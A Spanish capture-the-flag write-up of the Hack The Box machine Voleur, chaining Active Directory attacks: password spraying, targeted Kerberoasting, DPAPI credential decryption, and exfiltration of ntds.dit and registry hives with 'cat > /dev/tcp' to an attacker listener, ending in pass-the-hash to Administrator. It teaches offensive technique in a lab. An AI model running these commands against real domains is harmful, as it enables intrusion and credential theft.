---
creator: nohh022
pubDatetime: 2026-12-12T01:00:00Z
title: Voleur HTB
slug: voleur-htb
platform: HTB
ogImage: ../../assets/images/htb/voleur/voleur.jpg
featured: true
tags:
  - windows server 
  - active directory
  - dpapi
  - bloodhound
  - wsl
description:
  Write up de la máquina Voleur de la plataforma Hack The Box (HTB)
---

## Información General

![logo](../../assets/images/htb/voleur/voleur.jpg)

## Table of contents

## Enumeración

La máquina Voleur tiene la ip **10.129.232.130**  

Disponemos de las credenciales **ryan.naylor** : **HollowOct31Nyt**

### Descubrimiento de Puertos

Vamos a empezar enumerando todos los puertos abiertos de la máquina, así como los servicios y las versiones que se están ejecutando en ellos mediante la herramienta **nmap**.

```bash
nmap -sS -p- --open -sCV --min-rate 5000 -n -Pn 10.129.232.130

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 20XX-XX-XX XX:XX:XXZ)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: voleur.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
2222/tcp  open  ssh           OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 42:40:39:30:d6:fc:44:95:37:e1:9b:88:0b:a2:d7:71 (RSA)
|   256 ae:d9:c2:b8:7d:65:6f:58:c8:f4:ae:4f:e4:e8:cd:94 (ECDSA)
|_  256 53:ad:6b:6c:ca:ae:1b:40:44:71:52:95:29:b1:bb:c1 (ED25519)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: voleur.htb, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing

Host script results:
| smb2-time: 
|   date: 2026-12-07T23:24:38
|_  start_date: N/A
|_clock-skew: 6h59m59s
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
```

### Sincronización horario Windows Server

En el análisis de **nmap** observamos un **clock-skew**, es decir, hay un desfase entre la hora del Windows Server y la de nuestra máquina. Para solucionarlo, deshabilitamos la sincronización automática con **timedatectl** y sincronizamos la hora con el Windows Server mediante **rdate**.

```bash
sudo timedatectl set-ntp off
sudo rdate -n 10.129.232.130
```
 
### Samba

Agregamos los dominios **DC.voleur.htb** y **voleur.htb** a nuestro **/etc/hosts**.

```bash
echo 10.129.232.130 DC.voleur.htb voleur.htb | tee -a /etc/hosts
```

Comprobamos la validez de las credenciales que disponemos pero obtenemos **STATUS_NOT_SUPPORTED**.

```bash
nxc smb DC.voleur.htb -u ryan.naylor -p 'HollowOct31Nyt'
SMB         10.129.232.130  445    DC               [*]  x64 (name:DC) (domain:voleur.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         10.129.232.130  445    DC               [-] voleur.htb\ryan.naylor:HollowOct31Nyt STATUS_NOT_SUPPORTED 
```

Este error es debido al mecanismo de autenticación. Así que, mediante la opción `-k` de **NetExec** empleamos **Kerberos** para autenticarnos.

```bash 
nxc smb DC.voleur.htb -u ryan.naylor -p 'HollowOct31Nyt' -k
SMB         DC.voleur.htb   445    DC               [*]  x64 (name:DC) (domain:voleur.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         DC.voleur.htb   445    DC               [+] voleur.htb\ryan.naylor:HollowOct31Nyt 
```

Las credenciales son válidas. Por lo tanto, enumeramos los directorios compartidos de **Samba**.

```bash
nxc smb DC.voleur.htb -u ryan.naylor -p 'HollowOct31Nyt' -k --shares
SMB         DC.voleur.htb   445    DC               [*]  x64 (name:DC) (domain:voleur.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         DC.voleur.htb   445    DC               [+] voleur.htb\ryan.naylor:HollowOct31Nyt 
SMB         DC.voleur.htb   445    DC               [*] Enumerated shares
SMB         DC.voleur.htb   445    DC               Share           Permissions     Remark
SMB         DC.voleur.htb   445    DC               -----           -----------     ------
SMB         DC.voleur.htb   445    DC               ADMIN$                          Remote Admin
SMB         DC.voleur.htb   445    DC               C$                              Default share
SMB         DC.voleur.htb   445    DC               Finance                         
SMB         DC.voleur.htb   445    DC               HR                              
SMB         DC.voleur.htb   445    DC               IPC$            READ            Remote IPC
SMB         DC.voleur.htb   445    DC               IT              READ            
SMB         DC.voleur.htb   445    DC               NETLOGON        READ            Logon server share 
SMB         DC.voleur.htb   445    DC               SYSVOL          READ            Logon server share
```

Observamos los directorios **Finance**, **HR** e **IT**. Únicamente disponemos de permisos de lectura sobre **IT**, así que vamos a conectarnos al servicio de samba para ver su contenido.

Solicitamos un **Ticket Granting Ticket** (**TGT**) para nuestro usuario.

```bash
nxc smb DC.voleur.htb -u ryan.naylor -p 'HollowOct31Nyt' -k --generate-tgt 'ryan.naylor'
SMB         DC.voleur.htb   445    DC               [*]  x64 (name:DC) (domain:voleur.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         DC.voleur.htb   445    DC               [+] voleur.htb\ryan.naylor:HollowOct31Nyt 
SMB         DC.voleur.htb   445    DC               [+] TGT saved to: ryan.naylor.ccache
SMB         DC.voleur.htb   445    DC               [+] Run the following command to use the TGT: export KRB5CCNAME=ryan.naylor.ccache
```

El **TGT** se almacena en un archivo .ccache, cuya ruta guardamos en una variable de entorno.

```bash
export KRB5CCNAME="$(pwd)/ryan.naylor.ccache"
```

Utilizamos el **TGT** para conectarnos a samba.

```bash
impacket-smbclient -k DC.voleur.htb
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

Type help for list of commands
# shares
Share Name                Type            Comment
----------------------------------------------------------------------
ADMIN$                    DISK (SPECIAL)  Remote Admin
C$                        DISK (SPECIAL)  Default share
Finance                   DISK            
HR                        DISK            
IPC$                      IPC (SPECIAL)   Remote IPC
IT                        DISK            
NETLOGON                  DISK            Logon server share 
SYSVOL                    DISK            Logon server share 
# use IT
# ls
drw-rw-rw-          0  Wed Jan 29 04:10:01 2025 .
drw-rw-rw-          0  Thu Jul 24 16:09:59 2025 ..
drw-rw-rw-          0  Wed Jan 29 04:40:17 2025 First-Line Support
cd First-Line Support
# ls
drw-rw-rw-          0  Wed Jan 29 04:40:17 2025 .
drw-rw-rw-          0  Wed Jan 29 04:10:01 2025 ..
-rw-rw-rw-      16896  Thu May 29 18:23:36 2025 Access_Review.xlsx
# get Access_Review.xlsx
```

Dentro de **IT** tenemos un directorio **First-Line Support** que contiene un archivo de hoja de cálculo de Microsoft Excel (.xlsx). Nos lo bajamos y al tratar de abrirlo nos pide una contraseña.

Empleamos **John The Ripper** para obtenerla. En primer lugar, generamos el hash.

```bash
office2john Access_Review.xlsx > excel-hash.txt 
```

Usamos **john** y el diccionario **rockyou.txt** sobre el hash obtenido.

```bash
john excel-hash.txt --wordlist=/usr/share/wordlists/rockyou.txt

football1        (Access_Review.xlsx)
```

Obtenemos la contraseña **football1** y abrimos el archivo con ella.

![excel](../../assets/images/htb/voleur/excel.jpg)

En el archivo Excel encontramos un listado de usuarios y cuentas de servicio, junto con algunas contraseñas. Entre ellas, tenemos las de los usuarios svc_ldap, svc_winrm y todd.wolfe.

Realizamos un **password spraying attack** con las cuentas y contraseñas obtenidas.

```bash
nxc smb DC.voleur.htb -u users.txt -p passwords.txt -k --continue-on-success | grep -vE 'KDC_ERR_C_PRINCIPAL_UNKNOWN|KDC_ERR_PREAUTH_FAILED'
SMB         DC.voleur.htb   445    DC               [*]  x64 (name:DC) (domain:voleur.htb) (signing:True) (SMBv1:None) (NTLM:False)
 
SMB         DC.voleur.htb   445    DC               [+] voleur.htb\svc_ldap:M1XyC9pW7qT5Vn  
SMB         DC.voleur.htb   445    DC               [+] voleur.htb\svc_iis:N5pXyW1VqM7CZ8 
```

Tenemos las credenciales de:
- svc_iis:N5pXyW1VqM7CZ8 
- svc_ldap:M1XyC9pW7qT5Vn


### BloodHound

Vamos a utilizar **bloodhound-python** para recopilar información sobre las estructura del **Active Directory** (**AD**).

```bash
bloodhound-python -ns 10.129.232.130 -d 'voleur.htb' -u svc_iis -p 'N5pXyW1VqM7CZ8' -c all --zip
```

Esto nos genera un archivo **.zip** que subimos a **BloodHound** para visualizar gráficamente las relaciones entre los objectos del domino, así como, los **DACL** y **ACE**.

Tras revisarlo, averiguamos que la cuenta de servicio **svc_ldap** posee el privilegio **WriteSPN** sobre **svc_winrm**, cuenta pertenceciente al grupo **Remote Management Users**. Además, **svc_ldap** pertenece al grupo **restore_users**, que permite restaurar usuarios eliminados del AD.

![bloodhound-svc-ldap](../../assets/images/htb/voleur/bloodhound-svc-ldap.jpg)


## Movimiento Lateral
### Svc_ldap -> svc_winrm (WriteSPN)

Vamos a abusar del permiso **WriteSPN** que permite modificar el atributo **ServicePrincipalName** (**SPN**) de otro objeto.

Para ello, empleamos **targetedKerberoast** del repositorio de Github del usuario **ShutdownRepo**:

- https://github.com/ShutdownRepo/targetedKerberoast

Este script añadirá un **SPN** al usuario **svc_winrm** y posteriormente, solicitará un **Ticket-Granting Server** (**TGS**) de Kerberos que contendrá el hash de la contraseña del usuario.

Vamos a realizar la explotación pero antes, necesitamos solicitar un **TGT** para **svc_ldap**.

```bash
nxc smb DC.voleur.htb -u svc_ldap -p M1XyC9pW7qT5Vn -k --generate-tgt 'svc_ldap'
SMB         DC.voleur.htb   445    DC               [*]  x64 (name:DC) (domain:voleur.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         DC.voleur.htb   445    DC               [+] voleur.htb\svc_ldap:M1XyC9pW7qT5Vn 
SMB         DC.voleur.htb   445    DC               [+] TGT saved to: svc_ldap.ccache
SMB         DC.voleur.htb   445    DC               [+] Run the following command to use the TGT: export KRB5CCNAME=svc_ldap.ccache
```

Guardamos el ticket en una variable de entorno.

```bash
export KRB5CCNAME="$(pwd)/svc_ldap.ccache"
```

Empleamos **targetedKerberoast**.

```bash
python3 targetedKerberoast.py -v -d 'voleur.htb' -u svc_ldap -p M1XyC9pW7qT5Vn  --dc-host 'DC.voleur.htb' -k

[VERBOSE] SPN added successfully for (lacey.miller)
[+] Printing hash for (lacey.miller)
$krb5tgs$23$*lacey.miller$VOLEUR.HTB$voleur.htb/lacey.miller*$039ea7cbe38ea8ac...<SNIP>...593fb89d5b005488c2a50537
[VERBOSE] SPN removed successfully for (lacey.miller)
[VERBOSE] SPN added successfully for (svc_winrm)
[+] Printing hash for (svc_winrm)
$krb5tgs$23$*svc_winrm$VOLEUR.HTB$voleur.htb/svc_winrm*$3ad58617fc70c703...<SNIP>...399b2fd70b1b41d8fdd410399166
[VERBOSE] SPN removed successfully for (svc_winrm)
```

Hemos obtenido los hashes de **svc_winrm** y **lacey.miller**. Sólo nos interesa svc_winrm, así que guardamos todo el hash en un archivo y empleamos **John The Ripper** para romperlo.

```bash
john svc_winrm-hash.txt --wordlist=/usr/share/wordlists/rockyou.txt

AFireInsidedeOzarctica980219afi (?)     
```

Conseguimos la contraseña y comprobamos su validez con **NetExec**.

```bash
nxc smb DC.voleur.htb -u svc_winrm -p 'AFireInsidedeOzarctica980219afi' -k
SMB         DC.voleur.htb   445    DC               [*]  x64 (name:DC) (domain:voleur.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         DC.voleur.htb   445    DC               [+] voleur.htb\svc_winrm:AFireInsidedeOzarctica980219afi 
```

Solicitamos un **TGT** para **svc_winrm**.

```bash
nxc smb DC.voleur.htb -u svc_winrm -p 'AFireInsidedeOzarctica980219afi' -k --generate-tgt 'svc_winrm'
SMB         DC.voleur.htb   445    DC               [*]  x64 (name:DC) (domain:voleur.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         DC.voleur.htb   445    DC               [+] voleur.htb\svc_winrm:AFireInsidedeOzarctica980219afi 
SMB         DC.voleur.htb   445    DC               [+] TGT saved to: svc_winrm.ccache
SMB         DC.voleur.htb   445    DC               [+] Run the following command to use the TGT: export KRB5CCNAME=svc_winrm.ccache
```

Lo guardamos en una variable de entorno.

```bash
export KRB5CCNAME="$(pwd)/svc_winrm.ccache"
```

Ya que este usuario pertenece al grupo **Remote Management Users**, nos conectamos al servicio **Winrm**.

```bash
evil-winrm -i DC.voleur.htb -r voleur.htb -u svc_winrm -p 'AFireInsidedeOzarctica980219afi' -k svc_winrm.ccache

PS C:\Users\svc_winrm\Documents> dir ../Desktop
    Directory: C:\Users\svc_winrm\Desktop
Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         1/29/2025   7:07 AM           2312 Microsoft Edge.lnk
-ar---         12/7/2026   3:20 PM             34 user.txt
```

### Todd.wolfe

Dentro del **Windows Server**, listamos el directorio **Users**.

```powershell
PS C:\Users> dir

    Directory: C:\Users
Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----          6/5/2025   3:30 PM                Administrator
d-----         1/29/2025   7:11 AM                jeremy.combs
d-r---         1/28/2025  12:35 PM                Public
d-----         1/30/2025   3:39 AM                svc_backup
d-----         1/29/2025   4:47 AM                svc_ldap
d-----         1/29/2025   7:07 AM                svc_winrm
d-----         1/29/2025   4:53 AM                todd.wolfe
```

A continuación, listamos los usuarios mediante powershell.

```powershell
PS C:\Users\svc_winrm\Documents> net users

User accounts for \\
-------------------------------------------------------------------------------
Administrator            Guest                    jeremy.combs
krbtgt                   lacey.miller             marie.bryant
ryan.naylor              svc_backup               svc_iis
svc_ldap                 svc_winrm
```

Observamos una diferencia, el usuario **todd.wolfe** posee un directorio y se encontraba en el archivo de Excel pero, no está en el servidor. Esto indica que ha sido eliminado, por lo tanto, utilizamos al usuario **svc_ldap**, que pertenecía al grupo **restore_users**, para recuperar la cuenta de **todd.wolfe**.

```bash
bloodyad --host DC.voleur.htb -d 'voleur.htb'  -u svc_ldap -p 'M1XyC9pW7qT5Vn' -k set restore 'todd.wolfe'

[+] todd.wolfe has been restored successfully under CN=Todd Wolfe,OU=Second-Line Support Technicians,DC=voleur,DC=htb
```

Si recordamos la información obtenida en el archivo de Excel, vemos que aparecía una contraseña asociada a todd.wolfe, así que, verificamos si es correcta.

```bash
nxc smb DC.voleur.htb -u todd.wolfe -p 'NightT1meP1dg3on14' -k
SMB         DC.voleur.htb   445    DC               [*]  x64 (name:DC) (domain:voleur.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         DC.voleur.htb   445    DC               [+] voleur.htb\todd.wolfe:NightT1meP1dg3on14
```

### jeremy.combs (DPAPI Attack)

**Todd.wolfe** también puede leer el directorio **IT**, por lo tanto, generamos un **TGT** para conectarnos a samba y revisar su contenido.

```bash
nxc smb DC.voleur.htb -u todd.wolfe -p 'NightT1meP1dg3on14' -k --generate-tgt 'todd.wolfe'
SMB         DC.voleur.htb   445    DC               [*]  x64 (name:DC) (domain:voleur.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         DC.voleur.htb   445    DC               [+] voleur.htb\todd.wolfe:NightT1meP1dg3on14 
SMB         DC.voleur.htb   445    DC               [+] TGT saved to: todd.wolfe.ccache
SMB         DC.voleur.htb   445    DC               [+] Run the following command to use the TGT: export KRB5CCNAME=todd.wolfe.ccache
```

Guardamos el ticket.

```bash
export KRB5CCNAME="$(pwd)/todd.wolfe.ccache"
```

Nos conectamosa.

```bash
impacket-smbclient -k DC.voleur.htb

# use IT
# ls
drw-rw-rw-          0  Wed Jan 29 04:10:01 2025 .
drw-rw-rw-          0  Thu Jul 24 16:09:59 2025 ..
drw-rw-rw-          0  Wed Jan 29 10:13:03 2025 Second-Line Support
# cd Second-Line Support
# ls
drw-rw-rw-          0  Wed Jan 29 10:13:03 2025 .
drw-rw-rw-          0  Wed Jan 29 04:10:01 2025 ..
drw-rw-rw-          0  Wed Jan 29 10:13:06 2025 Archived Users
# cd Archived Users
# ls
drw-rw-rw-          0  Wed Jan 29 10:13:06 2025 .
drw-rw-rw-          0  Wed Jan 29 10:13:03 2025 ..
drw-rw-rw-          0  Wed Jan 29 10:13:16 2025 todd.wolfe
# cd todd.wolfe
# ls AppData/Roaming/Microsoft/Credentials
drw-rw-rw-          0  Wed Jan 29 10:13:09 2025 .
drw-rw-rw-          0  Wed Jan 29 10:13:09 2025 ..
-rw-rw-rw-        398  Wed Jan 29 08:13:50 2025 772275FAD58525253490A9B0039791D3
# get 772275FAD58525253490A9B0039791D3

# ls AppData/ROaming/Microsoft/Protect/S-1-5-21-3927696377-1337352550-2781715495-1110
drw-rw-rw-          0  Wed Jan 29 10:13:09 2025 .
drw-rw-rw-          0  Wed Jan 29 10:13:09 2025 ..
-rw-rw-rw-        740  Wed Jan 29 08:09:25 2025 08949382-134f-4c63-b93c-ce52efc0aa88
-rw-rw-rw-        900  Wed Jan 29 07:53:08 2025 BK-VOLEUR
-rw-rw-rw-         24  Wed Jan 29 07:53:08 2025 Preferred

# get 08949382-134f-4c63-b93c-ce52efc0aa88
``` 

Este usuario puede leer el directorio **Second-Line Support** donde se encuentra su directorio personal. 
Vamos a revisar dos directorios:
- El directorio `AppData/Roaming/Microsoft/Credentials`, donde Windows almacena credenciales protegidas mediante **DPAPI** (**Data Protection API**). En este directorio encontramos un objeto cifrado llamado `772275FAD58525253490A9B0039791D3`.
- El directorio `AppData/Roaming/Microsoft/Protect`, donde se encuentran los archivos relacionados con **DPAPI**, el mecanismo de encriptado de Windows. Dentro de este directorio tenemos una carpeta cuyo nombre corresponde al **SID** de un usuario `S-1-5-21-3927696377-1337352550-2781715495-1110`.

Con esta información, podemos realizar un **DPAPI Attack**. Este ataque consiste en emplear el propio sistema de encriptado de Windows para desencriptar el objeto deseado.

Para ello, nos descargamos:
- El archivo cifrado `772275FAD58525253490A9B0039791D3` del directorio `AppData/Roaming/Microsoft/Credentials`
- El archivo de masterkey que corresponde con `08949382-134f-4c63-b93c-ce52efc0aa88` del directorio `AppData/ROaming/Microsoft/Protect`

Una vez descargados, empleamos **dpapy.py**, proporcionándole el archivo de masterkey, la contraseña de nuestro usuario y el **SID** encontrado.

```bash
dpapi.py masterkey -file 08949382-134f-4c63-b93c-ce52efc0aa88 -password 'NightT1meP1dg3on14' -sid S-1-5-21-3927696377-1337352550-2781715495-1110

[MASTERKEYFILE]
Version     :        2 (2)
Guid        : 08949382-134f-4c63-b93c-ce52efc0aa88
Flags       :        0 (0)
Policy      :        0 (0)
MasterKeyLen: 00000088 (136)
BackupKeyLen: 00000068 (104)
CredHistLen : 00000000 (0)
DomainKeyLen: 00000174 (372)

Decrypted key with User Key (MD4 protected)
Decrypted key: 0xd2832547d1d5e0a01ef271ede2d299248d1cb0320061fd5355fea2907f9cf879d10c9f329c77c4fd0b9bf83a9e240ce2b8a9dfb92a0d15969ccae6f550650a83
```

Obtenemos la key para desencriptar el archivo `772275FAD58525253490A9B0039791D3`, por lo que, mediante el propio **dpapy.py** lo desencriptamos.

```bash
dpapi.py credential -file 772275FAD58525253490A9B0039791D3 -key 0xd2832547d1d5e0a01ef271ede2d299248d1cb0320061fd5355fea2907f9cf879d10c9f329c77c4fd0b9bf83a9e240ce2b8a9dfb92a0d15969ccae6f550650a83 

[CREDENTIAL]
LastWritten : 2025-01-29 12:55:19+00:00
Flags       : 0x00000030 (CRED_FLAGS_REQUIRE_CONFIRMATION|CRED_FLAGS_WILDCARD_MATCH)
Persist     : 0x00000003 (CRED_PERSIST_ENTERPRISE)
Type        : 0x00000002 (CRED_TYPE_DOMAIN_PASSWORD)
Target      : Domain:target=Jezzas_Account
Description : 
Unknown     : 
Username    : jeremy.combs
Unknown     : qT3V9pLXyN7W4m
```

Conseguimos las credenciales del usuario **jeremy.combs**.

```bash
nxc smb DC.voleur.htb -u jeremy.combs -p 'qT3V9pLXyN7W4m' -k
SMB         DC.voleur.htb   445    DC               [*]  x64 (name:DC) (domain:voleur.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         DC.voleur.htb   445    DC               [+] voleur.htb\jeremy.combs:qT3V9pLXyN7W4m 
```

### Svc_backup

El usuario **jeremy.combs** puede leer el contenido del directorio **IT**, así que, solitamos un **TGT** para conectarnos a samba y ver el contenido de dicho directorio.

```bash
nxc smb DC.voleur.htb -u jeremy.combs -p 'qT3V9pLXyN7W4m' -k --generate-tgt 'jeremy.combs'
SMB         DC.voleur.htb   445    DC               [*]  x64 (name:DC) (domain:voleur.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         DC.voleur.htb   445    DC               [+] voleur.htb\jeremy.combs:qT3V9pLXyN7W4m 
SMB         DC.voleur.htb   445    DC               [+] TGT saved to: jeremy.combs.ccache
SMB         DC.voleur.htb   445    DC               [+] Run the following command to use the TGT: export KRB5CCNAME=jeremy.combs.ccache
```

Guardamos el ticket.

```bash
export KRB5CCNAME="$(pwd)/jeremy.combs.ccache"
```

Nos conectamos a samba.

```bash
impacket-smbclient -k DC.voleur.htb

# use IT
# ls
drw-rw-rw-          0  Wed Jan 29 04:10:01 2025 .
drw-rw-rw-          0  Thu Jul 24 16:09:59 2025 ..
drw-rw-rw-          0  Thu Jan 30 11:11:29 2025 Third-Line Support
# cd Third-Line Support
# ls
drw-rw-rw-          0  Thu Jan 30 11:11:29 2025 .
drw-rw-rw-          0  Wed Jan 29 04:10:01 2025 ..
-rw-rw-rw-       2602  Thu Jan 30 11:11:29 2025 id_rsa
-rw-rw-rw-        186  Thu Jan 30 11:07:35 2025 Note.txt.txt
# get id_rsa
# get Note.txt.txt
```

Tenemos un nuevo directorio **Third-Line Support** que posee una **id_rsa** y una nota, la cual nos dice:

```text
Jeremy,
I've had enough of Windows Backup! I've part configured WSL to see if we can utilize any of the backup tools from Linux.
Please see what you can set up.
Thanks,
Admin  
```

Esta nota nos indica que la id_rsa pertenece al usuario svc_backup, encargado de los backups del sistema, y que se utiliza para conectarse al **Windows Subsystem Linux** (**WSL**).

Nos conectamos al servicio **SSH** del puerto 2222 como el usuario svc_backup empleando su id_rsa.

```bash
ssh svc_backup@voleur.htb -i id_rsa -p 2222
```

## Escalada de Privilegios
### Administrator (AD Credential Dumping)

Revisando el directorio **mnt** vemos que el Windows Server está montado en él. Si miramos el contenido del directorio **Third-Line Support** de **IT** encontramos un nuevo directorio **Backups**.

```bash
svc_backup@DC:~$ ls -la /mnt/c/IT/Third-Line\ Support/

dr-xr-xr-x 1 svc_backup svc_backup 4096 Jan 30  2025 .
dr-xr-xr-x 1 svc_backup svc_backup 4096 Jan 29  2025 ..
drwxrwxrwx 1 svc_backup svc_backup 4096 Jan 30  2025 Backups
-r-xr-xr-x 1 svc_backup svc_backup  186 Jan 30  2025 Note.txt.txt
-r-xr-xr-x 1 svc_backup svc_backup 2602 Jan 30  2025 id_rsa

svc_backup@DC:~$ ls -la /mnt/c/IT/Third-Line\ Support/Backups/

drwxrwxrwx 1 svc_backup svc_backup 4096 Jan 30  2025  .
dr-xr-xr-x 1 svc_backup svc_backup 4096 Jan 30  2025  ..
drwxrwxrwx 1 svc_backup svc_backup 4096 Jan 30  2025 'Active Directory'
drwxrwxrwx 1 svc_backup svc_backup 4096 Jan 30  2025  registry
```

Dentro de él, encontramos los archivos **ntds.dit**, **SECURITY** y **SYSTEM**.

```bash
svc_backup@DC:~$ ls -la /mnt/c/IT/Third-Line\ Support/Backups/Active\ Directory/

drwxrwxrwx 1 svc_backup svc_backup     4096 Jan 30  2025 .
drwxrwxrwx 1 svc_backup svc_backup     4096 Jan 30  2025 ..
-rwxrwxrwx 1 svc_backup svc_backup 25165824 Jan 30  2025 ntds.dit
-rwxrwxrwx 1 svc_backup svc_backup    16384 Jan 30  2025 ntds.jfm

svc_backup@DC:~$ ls -la /mnt/c/IT/Third-Line\ Support/Backups/registry/

drwxrwxrwx 1 svc_backup svc_backup     4096 Jan 30  2025 .
drwxrwxrwx 1 svc_backup svc_backup     4096 Jan 30  2025 ..
-rwxrwxrwx 1 svc_backup svc_backup    32768 Jan 30  2025 SECURITY
-rwxrwxrwx 1 svc_backup svc_backup 18350080 Jan 30  2025 SYSTEM
```

- NTDS.dit: es la base de datos del AD que almacena información de los usuarios, grupos y equipos del dominio, incluidos los hashes de las contraseñas.
- SYSTEM: hive del registro de Windows que contiene información para determinados mecanismos criptográficos del sistema.
- SECURITY: hive del registro que almacena información relacionada con la seguridad local y los secretos gestionados por LSA (Local Security Authority).

Nos pasamos estos archivos a nuestro equipo.

```bash
svc_backup@DC:~$ cat /mnt/c/IT/Third-Line\ Support/Backups/registry/SYSTEM >/dev/tcp/10.XX.XX.XX/2222
svc_backup@DC:~$ cat /mnt/c/IT/Third-Line\ Support/Backups/registry/SECURITY >/dev/tcp/10.XX.XX.XX/2222
svc_backup@DC:~$ cat /mnt/c/IT/Third-Line\ Support/Backups/Active\ Directory/ntds.dit >/dev/tcp/10.XX.XX.XX/2222
```

```bash
nc -nlvp 2222 > SYSTEM
nc -nlvp 2222 > SECURITY
nc -nlvp 2222 > ntds.dit
```

Usamos **impacket-secretsdump** junto con los archivos obtenidos para extraer el **NTLM Hash** del usuario **Administrator**. 

```bash
impacket-secretsdump LOCAL -security SECURITY -system SYSTEM -ntd ntds.dit

<SNIP>
Administrator:500:aad3b435b51404eeaad3b435b51404ee:e656e07c56d831611b577b160b259ad2:::
<SNIP>
``` 

Comprobamos la validez del NTLM Hash.

```bash
nxc smb DC.voleur.htb -u Administrator -H 'e656e07c56d831611b577b160b259ad2' -k
SMB         DC.voleur.htb   445    DC               [*]  x64 (name:DC) (domain:voleur.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         DC.voleur.htb   445    DC               [+] voleur.htb\Administrator:e656e07c56d831611b577b160b259ad2 (Pwn3d!)
```

Por último, nos conectamos al Windows Server como el usuario **Administrator** mediante un **Pass The Hash** (**PTH**). 

```bash
impacket-wmiexec voleur.htb/Administrator@DC.voleur.htb -k -no-pass -hashes :e656e07c56d831611b577b160b259ad2

C:\>whoami
voleur\administrator

C:\>dir C:\Users\Administrator\Desktop
 
 Directory of C:\Users\Administrator\Desktop
06/05/2025  02:33 PM    <DIR>          .
06/05/2025  02:30 PM    <DIR>          ..
01/29/2025  01:12 AM             2,308 Microsoft Edge.lnk
12/07/2026  06:35 PM                34 root.txt
``` 